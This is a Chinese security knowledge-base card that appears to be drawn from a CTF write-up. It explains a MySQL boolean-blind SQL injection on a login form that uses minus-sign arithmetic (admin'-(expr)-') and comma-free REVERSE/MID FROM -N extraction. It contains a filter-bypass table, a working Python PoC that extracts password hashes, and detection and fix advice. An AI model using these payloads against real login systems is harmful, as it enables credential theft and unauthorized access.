---
id: web-generic-sqli-mysql-minus-arithmetic-boolean-blind-reverse-mid-from-negative
title: MySQL 引号内减号布尔盲注：admin'-(布尔表达式)-' 借字符串隐式转 0 得 0/-1 与 username 列数值比较（真→username error、假→password error），配 MID(...FROM -N)+REVERSE+FROM -1 免逗号倒序取哈希字符
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-minus-arithmetic-boolean-blind-reverse-mid-from-negative
tags:
- sqli
- mysql
- boolean-blind
- implicit-cast
- arithmetic
- waf-bypass
- keyword-filter
- comma-forbidden
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1442
  verified_at: '2026-12-20T22:29:20+08:00'
  notes: 已对照原文与关键截图核对：admin'-(expr)-' 闭合后字符串隐式转 0 得 0/-1、与 username 列比较的 username error/password error oracle 方向（-0 命中行→password error、-1 无行→username error）、MID(...from(-i))/REVERSE/from(-1) 免逗号倒序截取、ascii(...)=ord(c) 脚本与原文一致；过滤表与 370/367 长度差、illegal character 回显已核对；原文 21 图中 08/09/12/13/21 抽查一致；非组件漏洞，无 affected_versions，cve=[]。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-minus-arithmetic-boolean-blind-reverse-mid-from-negative/
draft: false
kb_aliases:
- 减号布尔盲注
- admin'-0-' 布尔盲注
- '''-0-'' 登录盲注'
- MySQL 减号 oracle
- MID FROM -N 倒序截取
- 无逗号 REVERSE 盲注
- username error 布尔 oracle
- 引号内减号闭合盲注
---

## 一句话结论

登录框 `uname` 拼进 `username='$uname'`，黑名单过滤 and/or/union/xor/like/regexp、逗号、空格、`#`、`&`、`*`、反引号、`|` 等，提示只剩 `! != = + - ^ %` 能用。用 `admin'-(布尔表达式)-'` 闭合引号：`'admin' - (expr) - ''` 中 `'admin'` 与 `''` 在数值上下文隐式转 0，expr 真得 1 → 整体 `-1`、假得 0 → 整体 `0`；后台拿结果与 `username` 列比较（字符串列转数字），`username=-1` 无行 → 回显 `username error`，`username=0` 命中行 → 回显 `password error`。以此响应差作布尔 oracle，用 `ascii(mid(REVERSE(MID((passwd)from(-i)))from(-1)))=ord(c)` 免逗号地从哈希末尾逐字符拖出 `passwd` 列。

## 原理

- 入口：POST `login.php`，参数 `uname`（注入点）与 `passwd`（任意值如 `sky`/`111`）。三种回显（原文响应体）：
  - `<script> alert('username error!!@_@')...`（按用户名查无此行，约 81 字节）
  - `<script> alert('password error!!@_@')...`（用户命中但密码不匹配，约 81 字节）
  - `<script> alert('illegal character!!@_@')...`（命中黑名单，84 字节）——便于 fuzz 过滤表
- 过滤表（原文 Burp Intruder fuzz，长度 370/367 两档区分被拦/放行）：关键词与函数 AND、OR、XOR、UNION、LIKE、REGEXP、RLIKE、ORDER、OUTFILE、INFILE、IGNORE、FOR、FORCE、FOREIGN、HIGH_PRIORITY、LOW_PRIORITY、SEPARATOR、IS NULL、IS NOT NULL、NOT IN、NOT LIKE、NOT REGEXP、BIT_AND()、BIT_XOR()、BIT_OR()、FLOOR()、RAND()、ORD()、PASSWORD()、LOAD_FILE()、EXPORT_SET()、FORMAT()、DATE_FORMAT()、TIME_FORMAT()、PROCEDURE ANALYSE()、SOUNDS LIKE 等；符号 `#`、`&`、`*`、反引号、逗号 `,`、`|`、`||`、`>>` 等。放行：提示里的 `! != = + - ^ %`，以及 `-`、`=`、`(`、`)`、单引号、`>`，还有 `from`/`ascii`/`mid`/`reverse`/`passwd` 这些词（`ADD`、`ALL`、`ABS()` 也未被拦）。
- **闭合**：`admin'` 闭合 `username='`。
- **减号算术 oracle**：`username='admin'-(expr)-''` 等价于 `username = ('admin' - (expr) - '')`：
  - `'admin'`（非数字字符串）在数值上下文转 0；`''` 也转 0；
  - expr 是布尔表达式，真为 1、假为 0 → 结果 `0 - 1 - 0 = -1` 或 `0 - 0 - 0 = 0`；
  - 与字符串列 `username` 比较时列值也转数字（`'admin'`/`'sky'` 等非数字 → 0）：`username = -1` 不成立 → 0 行 → `username error`；`username = 0` 成立（0=0）→ 命中 → 进密码校验 → `password error`。
  - 原文在 mysql 命令行验证：`select 'admin'-1-'';` → -1；`select 'admin'-0-'';` → 0；`select * from test where usrname=0;` 返回整行（1 warning）。
- **oracle 映射**：布尔表达式为真 ↔ 回显 `username error!!@_@`；为假 ↔ `password error!!@_@`（与直觉相反：行存在对应条件为假）。原文实测 `uname=admin'-0-'` → password error（作者称「-0 为 true」），`uname=admin'-1-'` → username error。
- **免逗号倒序取字符**：逗号被滤 → 用 `mid(str from pos)` 的 FROM 语法；位置取负 → `MID((passwd)from(-i))` 取末尾 i 个字符；`REVERSE(...)` 反转后，`mid(... from(-1))` 取最后一个字符 = 原串倒数第 i 个字符。i 从 1 递增即从哈希末尾往前读。
- **比较**：`ascii(...)=ord(c)`（原文脚本，字符集缩成 md5 的 `0-9a-f`），也可用 `>N` 判断做二分。
- 原文脚本逐位拿到 `005b81fd960f61505237dbb7a3202910`——这是 md5 的反序（开头就是末位），反转即 `0192023a7bbd73250516f069df18b500` = md5(`admin123`)，查得明文 `admin123`。列名 `passwd` 是作者按登录表单 input 的 name 猜的（作者自注非确证）。
- 后续：用 `admin/admin123` 登录进入一个命令执行页面，输入 `ls` 直接拿到 flag——这部分只是弱口令 + 命令页，不是本卡的注入手法。

## 触发条件

- 后端 MySQL，登录处字符串拼接且可控内容位于单引号内（`username='$uname'`）；
- 黑名单过滤 and/or/union/xor/like/regexp 等关键词、逗号、空格、`# & * 反引号 |` 等符号，但放行 `-`、`=`、`(`、`)`、`'`、`>`、`!`、`^`、`%` 与 `from`/`ascii`/`mid`/`reverse` 等词；
- `username` 列是非数字开头的字符串（隐式转 0，使 `username=0` 命中），且登录失败回显区分「用户名错」与「密码错」（oracle）；
- 被拦时也有可区分回显（illegal character），便于 fuzz 出过滤表。

## 利用步骤

1. 探闭合与过滤：`uname=admin&passwd=111` → password error；`uname=admin'||'='` → illegal character（`||` 被拦）；用 Burp Intruder 对 SQL 关键词/符号字典 fuzz，记录被拦项。
2. 注意到提示 `! != = + - ^ %` 是放行符号；用 `-` 闭合：`uname=admin'-0-'` → password error（条件成立）；`uname=admin'-1-'` → username error（不成立）。
3. 构造盲注：`admin'-(ascii(mid(REVERSE(MID((passwd)from(-i)))from(-1)))=ord(c))-'`（或把 `=` 换成 `>` 做二分）。
4. 写脚本 i=1..32、c 遍历小写十六进制，响应含 `username error!!@_@` 即命中，逐位拼出反序哈希。
5. 反转得到 md5 `0192023a7bbd73250516f069df18b500` → 查得 `admin123`；`admin/admin123` 登录。
6. 登录后的命令页执行 `ls` 得到 flag（原文终点）。

## PoC

```python
# 原文脚本（地址/会话为占位）
import requests
url = "http://<host>/<path>/login.php"
cookie = {'PHPSESSID': '<session>'}
password = ""
for i in range(1, 33):
    for j in '0123456789abcdef':  # 先猜是 md5，缩小遍历集
        payload = "admin'-(ascii(mid(REVERSE(MID((passwd)from(-" + str(i) + ")))from(-1)))=" + str(ord(j)) + ")-'"
        data = {'uname': payload, 'passwd': 'sky'}
        r = requests.post(url=url, cookies=cookie, data=data)
        if "username error!!@_@" in r.text:
            password += j
            print(password)
            break
# 输出 005b81fd960f61505237dbb7a3202910，反转即 md5('admin123')
```

```sql
-- 隐式转换与减号验证
select 'admin'-1-'';                     -- -1
select 'admin'-0-'';                     -- 0
select * from test where usrname=0;      -- 非数字字符串列 0=0 命中整行（1 warning）

-- 拼接后的盲注条件（真→1→ -1 → 无行 → username error；假→0→ 0 → 命中 → password error）
-- username='admin'-(ascii(mid(REVERSE(MID((passwd)from(-1)))from(-1)))=ord('0'))-''
```

## 变体与关联

- [[web-generic-sqli-mysql-false-injection-implicit-cast-constant-true]]：同为「MySQL 把字符串隐式转 0」的 False 注入卡（它用 `'+'`/`|0#`/`=0<=>1#` 造恒真、用 `^!` 异或做盲注）；本卡是「用 `-` 把布尔表达式变成 0/-1 + 行存在性 oracle（真→无行）+ REVERSE/MID FROM -N 倒序取字符」这一套 payload 与判定，PoC 与 oracle 映射不同。
- [[web-generic-sqli-login-paren-space-mid-from-for-time-blind]]：同为免逗号 `mid(str from N for 1)` 登录盲注，但走时间 oracle。
- [[web-generic-sqli-login-quote-escape-tab-substr-from-for-ascii-blind]]：同为 `substr(... from N for M)` 免逗号的 ascii 盲注（引号用 `\` 吞掉）。
- [[web-generic-sqli-function-blocked-datadir-division-boolean-blind]]：同为函数/逗号被禁时的布尔盲注（除零作 oracle）。
- 变体：布尔表达式换 `>`/`<` 数字二分；`expr` 换成 `(ascii(...)^N)`、`!(...)` 等；`substr` 与 `mid` 等价；`REVERSE` 可换 `right()`（若放行）；`from(-i)` 也可正向 `from(i)` 逐位。
- 边界：`username` 列以数字开头时 `username=0` 按前缀截断比较、可能不成立；预处理语句/严格类型比较不成立；`-` 也被滤时需改 `^`/`%` 等放行符号构造；回显不区分 username/password error 时 oracle 不成立。

## 检测与防御

- 修复：参数化查询/预编译，用户名查询与密码校验都走绑定参数；不把用户输入拼进 SQL。
- 检测：登录参数出现 `'-`、`-(`、`from(-`、`REVERSE(`、`MID(`、`ascii(` 组合，或同一账号高频请求且响应在两种报错间切换；WAF 补「引号内 `-`/`^`/`%` + `from(-`/`reverse(`」规则。
- 加固：登录失败统一提示（不区分用户名不存在/密码错误），避免差分 oracle；数据库严格模式、错误不回显。
